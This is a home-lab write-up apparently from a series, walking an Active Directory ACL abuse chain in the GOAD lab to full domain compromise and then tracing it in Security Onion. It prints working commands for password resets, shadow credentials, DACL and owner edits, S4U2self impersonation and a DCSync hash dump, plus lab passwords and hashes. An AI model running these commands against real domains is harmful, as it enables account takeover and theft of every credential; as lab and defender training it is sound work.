# Episode 5: ACL Abuse Chain

This is the longest one yet. Not because the final attack was especially hard, but because getting there took a real tooling saga, a dead end that turned out to be a legitimate Windows security feature working exactly as designed, and a defender-side investigation with its own honest struggles. Worth it though, this one ends in full domain compromise.

## Setting up BloodHound, the hard way

First real decision: do this the way an actual attacker would, which means BloodHound, not just reading GOAD's own config dump like I've been doing to find targets. Spun up BloodHound Community Edition via Docker directly on Kali.

That part went fine. What didn't go fine was collecting the actual data. The standard `bloodhound-python` tool turns out to be built for BloodHound's *legacy* version, not Community Edition, and the two don't speak quite the same schema. Spent a good while patching JSON files by hand, fixing fields that the old tool exports as numbers when BloodHound CE expects strings. Then found the actually-correct collector (`bloodhound-ce-python`, a separate tool entirely) and hit a *real bug* in it: it successfully resolves local admin group membership live, I could watch it happening, but then writes an empty array to the output file regardless. Fixed that one by hand too, rebuilding the correct structure from BloodHound's own published schema.

Also fought the Cypher query editor itself more than once. Typing `n:User` inline got silently mangled. A domain name I typed got autocompleted into the wrong domain without me noticing at first. Returning a property value (`u.name`) instead of a full node (`u`) silently shows "no results" even when data exists, that one cost real time before I figured out the pattern.

None of this is exciting to read about, I know, but it's genuinely most of what "running BloodHound" actually involves in practice.

## Finding the ACL chains

Once the data was actually collecting properly, `sevenkingdoms.local` turned out to have several real, distinct ACL abuse paths baked in on purpose:

- `lord.varys` has `GenericAll` directly on Domain Admins. One hop, straight to the top.
- `renly.baratheon` has `WriteDacl` on the Crownlands OU, which contains ten user accounts including two already-Domain-Admin ones.
- A much longer chain starting from `tywin.lannister`, winding through five other accounts and three groups, ending at the domain controller's own computer account.

Also checked the domain's actual password policy while I was in there, since I wanted to be honest about it either way: minimum length of five characters, and complexity requirements turned off entirely. That's a real, documented weakness, worth saying plainly rather than skipping past it.

Tried a password spray first, `winter`, `Password123!`, the usual suspects, capped well under the lockout threshold. Nothing. Checked for AS-REP roastable accounts and Kerberoastable accounts too. Nothing. In the end, decided to start the chain from a credential I already knew from GOAD's own config dump, specifically picking an account that's actually *part* of a real ACL chain rather than one that's already fully privileged, so the technique itself still gets demonstrated properly. Worth being upfront about that choice rather than pretending it was a "real" credential-gaining step, it wasn't, the actual exploitation starts from there.

## A dead end that turned out to be a real security feature

First instinct was to go after `renly.baratheon`'s path, since Crownlands contains two Domain Admin accounts already. Seemed like the efficient play.

Checked the tool I'd use (`dacledit`, part of Impacket, though on this Kali it's actually named `impacket-dacledit`) and its own help text had a specific warning: the inheritance flag it sets explicitly does *not* apply to objects with `adminCount=1`. Checked directly, both Domain Admin accounts in that OU have exactly that flag set.

![adminCount confirmed on both Domain Admin accounts](episode-5-media/23-ldapsearch-admincount-confirmed-both-1.png)

This is Active Directory's AdminSDHolder mechanism doing precisely what it's designed to do: members of protected groups get their inheritance stripped specifically so this kind of attack doesn't work. Confirmed it even more precisely by reading GOAD's own config, the permission itself was never even configured to be inheritable in the first place. A quick search turned up someone else's writeup of this exact lab hitting the identical wall and giving up on it the same way. Good to know it wasn't just me missing something.

## The real chain: tywin.lannister to full domain compromise

Pivoted to the longer chain instead, and this time verified every single hop directly against BloodHound's own graph rather than trusting any outside writeup, since an earlier, less careful check of mine had already disagreed slightly with what I found later.

```
tywin.lannister    --(ForceChangePassword)--> jaime.lannister
jaime.lannister    --(GenericWrite)--------> joffrey.baratheon
joffrey.baratheon  --(WriteDacl)-----------> tyron.lannister
tyron.lannister    --(AddSelf)-------------> Small Council (group)
Small Council      --(AddMember)-----------> DragonStone (group)
DragonStone        --(WriteOwner)----------> Kingsguard (group)
Kingsguard         --(GenericAll)----------> stannis.baratheon
stannis.baratheon  --(GenericAll)----------> kingslanding (the DC itself)
```

Every account along the way checked clean for `adminCount`, no AdminSDHolder landmine this time. And the first four hops matched GOAD's own config file word for word, this is clearly the lab's actual intended design, not something I stitched together.

Worth a quick explainer on what these rights actually mean, since the chain only makes sense once you know what each one grants:

- **`ForceChangePassword`** does exactly what it sounds like, reset someone's password outright, no need to know their old one.
- **`GenericWrite`** lets you write to most of an account's attributes, but notably not its password directly. That's why hop 2 needed a trick instead of a plain reset, write access to the right attribute can still get you a usable credential a different way.
- **`WriteDacl`** does not give you control over an object, it gives you the right to edit *who else* has control over it. On its own it does nothing, you still have to use it to grant yourself a real right before it's worth anything.
- **`AddSelf`** and **`AddMember`** sound similar but aren't. `AddSelf` only lets an account add *itself* to a group, nothing else, which turns out to matter a lot mechanically, more on that below. `AddMember` is the normal, unrestricted version, add anyone.
- **`WriteOwner`** lets you make yourself the owner of an object. Ownership alone still isn't control though, it comes with an automatic, built-in right to edit that object's permissions, so it's really just a slower path to the same place `WriteDacl` gets you.
- **`GenericAll`** is the simple one, full control, do anything to the object including resetting its password directly.

**Hop 1**, reset `jaime.lannister`'s password straight away using `tywin.lannister`'s rights, no old password needed for this particular right:

```bash
net rpc password jaime.lannister 'NewPassw0rd123!' \
  -U 'sevenkingdoms.local/tywin.lannister%powerkingftw135' -S 192.168.10.10
```

Confirmed with a quick login check, moved on. Then hit the first real snag of execution: `certipy`, the tool for the next step, also turned out to be named something else entirely on this Kali (`certipy-ad`). Second time a tool name didn't match what I expected, starting to notice the pattern.

## The clock problem

**Hop 2** uses shadow credentials, writing a fake certificate-backed login method onto `joffrey.baratheon`'s account, then using it to extract his real password hash without ever touching his actual password:

```bash
certipy-ad shadow auto -u 'jaime.lannister@sevenkingdoms.local' -p 'NewPassw0rd123!' \
  -account 'joffrey.baratheon' -dc-ip 192.168.10.10
```

It failed immediately with a clock skew error.

Measured the actual gap rather than guess: just over seven hours, confirmed with `ntpdate -q`. Kerberos tickets are time-sensitive by design, a handful of minutes of drift is tolerated, seven hours absolutely is not. Turned out this exact issue had already been found and partially fixed earlier in this lab's life, on a different domain controller, and simply hadn't been applied yet to this one. Fixed it directly from the Proxmox host itself, no login needed at all, by using the VM's own guest agent to run the fix as SYSTEM:

```bash
qm guest exec 108 -- cmd /c w32tm /config /manualpeerlist:"192.168.10.1" /syncfromflags:manual /reliable:yes /update
qm guest exec 108 -- cmd /c net start w32time
qm guest exec 108 -- cmd /c w32tm /resync /force
```

![Clock successfully resynced](episode-5-media/35-clock-check-date-and-net-rpc-time-fail.png)

Reran the exact same shadow credentials command from hop 2 and this time it worked cleanly, out came `joffrey.baratheon`'s real password hash.

## Finishing the chain

With the clock fixed, the rest of the chain went through cleanly, hop by hop, each one using whatever right the previous hop had just handed over.

**Hop 3**, turn `joffrey.baratheon`'s `WriteDacl` into actual control, using his stolen hash directly rather than a password:

```bash
impacket-dacledit -action write -rights FullControl -principal 'joffrey.baratheon' \
  -target 'tyron.lannister' 'sevenkingdoms.local/joffrey.baratheon' \
  -hashes ':3b60abbc25770511334b3829866b08f1' -dc-ip 192.168.10.10
```

**Hop 4**, now with full control, reset the next account's password directly:

```bash
net rpc password tyron.lannister 'NewTyronPassword123!' \
  -U 'sevenkingdoms.local/joffrey.baratheon%3b60abbc25770511334b3829866b08f1' \
  --pw-nt-hash -S 192.168.10.10
```

**Hop 5**, add myself to the first group. This one failed outright over the normal tool, `NT_STATUS_ACCESS_DENIED`:

```bash
net rpc group addmem "Small Council" tyron.lannister \
  -U 'sevenkingdoms.local/tyron.lannister%NewTyronPassword123!' -S 192.168.10.10
```

Turned out that specific right, `AddSelf`, is a special kind of permission that only works through a direct LDAP write, not through the usual Windows networking tools. Switched to `ldapmodify` and it went through cleanly:

```bash
ldapmodify -x -H ldap://192.168.10.10 -D "tyron.lannister@sevenkingdoms.local" \
  -w 'NewTyronPassword123!' <<EOF
dn: CN=Small Council,OU=Crownlands,DC=sevenkingdoms,DC=local
changetype: modify
add: member
member: CN=tyron.lannister,OU=Westerlands,DC=sevenkingdoms,DC=local
EOF
```

![LDAP add-self succeeding where the normal tool failed](episode-5-media/47-ldapmodify-addself-small-council-success.png)

**Hop 6**, joined the next group the normal way, this right wasn't the "self only" kind so the usual tool worked fine:

```bash
net rpc group addmem "DragonStone" tyron.lannister \
  -U 'sevenkingdoms.local/tyron.lannister%NewTyronPassword123!' -S 192.168.10.10
```

**Hop 7**, took ownership of the final group (`Kingsguard`, previously owned by the lab's own provisioning account, `vagrant`), then granted myself control of it, then joined it:

```bash
impacket-owneredit -action write -new-owner 'tyron.lannister' -target 'Kingsguard' \
  'sevenkingdoms.local/tyron.lannister:NewTyronPassword123!' -dc-ip 192.168.10.10
impacket-dacledit -action write -rights FullControl -principal 'tyron.lannister' \
  -target 'Kingsguard' 'sevenkingdoms.local/tyron.lannister:NewTyronPassword123!' -dc-ip 192.168.10.10
net rpc group addmem "Kingsguard" tyron.lannister \
  -U 'sevenkingdoms.local/tyron.lannister%NewTyronPassword123!' -S 192.168.10.10
```

**Hop 8**, reset the last human account's password directly:

```bash
net rpc password stannis.baratheon 'NewStannisPassword123!' \
  -U 'sevenkingdoms.local/tyron.lannister%NewTyronPassword123!' -S 192.168.10.10
```

**Hop 9**, same shadow credentials trick as hop 2, this time targeting the domain controller's own computer account directly:

```bash
certipy-ad shadow auto -u 'stannis.baratheon@sevenkingdoms.local' -p 'NewStannisPassword123!' \
  -account 'KINGSLANDING$' -dc-ip 192.168.10.10
```

That gave me the DC's own machine account hash. From there, a Kerberos trick (S4U2self, asking for a ticket to itself while claiming to be Administrator) to get a usable, Administrator-level credential, no password of the real Administrator account ever touched:

```bash
impacket-getST -spn 'cifs/kingslanding.sevenkingdoms.local' -impersonate 'Administrator' -self \
  'sevenkingdoms.local/KINGSLANDING$' -hashes ':3e27f67af85b0fc2b367d2cd63a459fa' -dc-ip 192.168.10.10
```

And finally, cash that ticket in for everything:

```bash
impacket-secretsdump -k -no-pass -just-dc \
  sevenkingdoms.local/administrator@kingslanding.sevenkingdoms.local \
  -target-ip 192.168.10.10 -dc-ip 192.168.10.10
```

That last step ran into one more small, honest snag: it failed silently at first because of DNS, Kali was asking the wrong server to resolve the domain controller's name. Worked around it with `-target-ip`, telling the tool the correct IP address directly, while still using the proper hostname for everything Kerberos cared about.

![Full domain compromise, every account's hash dumped](episode-5-media/73-secretsdump-kerberos-keys-ntlm-hashes.png)

That's full domain compromise. Every single account's password hash, dumped straight from the DC.

## Switching to the defender's side

Same as every episode, now the other hat. Treat it cold, see what Security Onion actually caught.

Opened Alerts and there it was: **"Active Directory Replication from Non Machine Account"**, critical severity. That's the textbook name for exactly what I'd done, a regular-looking user account pulling data a domain controller's own machine account is supposed to pull, not a person.

![The alert that caught the final step](episode-5-media/76-securityonion-alerts-three-groups.png)

## Tracing it backward, including a genuine unsolved mystery (eventually solved)

Tried pivoting off the alert's own session identifier to find what came before it. Hit a real wall here, searching for that exact value, even copied straight from a document I had open, kept returning nothing. No good explanation for that one at the time.

![A search that should have worked, and didn't](episode-5-media/78-logonid-search-mystery-zero-results.png)

Pivoted instead to the password reset and group membership events directly, since those have their own well-known event types. That worked beautifully, found every single reset and every group addition, in the exact right order, each one lining up with a real step of the attack.

![The whole chain reconstructed purely from the DC's own logs](episode-5-media/84-password-reset-events-found.png)

Also found a real, genuine logging gap while I was in there: the specific category of auditing that would have shown the permission and ownership changes themselves wasn't turned on anywhere in this environment, confirmed not just on this one server but across the whole monitored estate. Turned it on properly, same as fixing any other gap this series has found.

![Confirming the fix actually took](episode-5-media/90-auditpol-fix-verified.png)

Went back to that earlier mystery once the rest was solid, and this time cracked it: instead of searching for the session ID directly, searched by time and event type instead, and read the matching record by eye. Found it immediately, a successful logon as Administrator, a few hundred milliseconds before the actual data pull, authenticated over Kerberos, flagged specifically as an "impersonation" logon rather than a direct one. That flag alone is basically the log-level fingerprint of the exact trick I'd used.

![The session behind the attack, finally confirmed](episode-5-media/92-full-resolution-new-logon-0x1822800.png)

Even better, that same record had the attacking machine's own IP address sitting right there in plain text. A defender watching this closely would have had everything they needed.

## Where this leaves things

Full compromise, fully reconstructed from the defending side too, with one genuine, documented logging gap found and closed along the way. Next episode crosses an actual forest boundary for the first time, not through Active Directory's own trust relationships this time, but through a completely different kind of trust that most people don't think to watch nearly as closely.
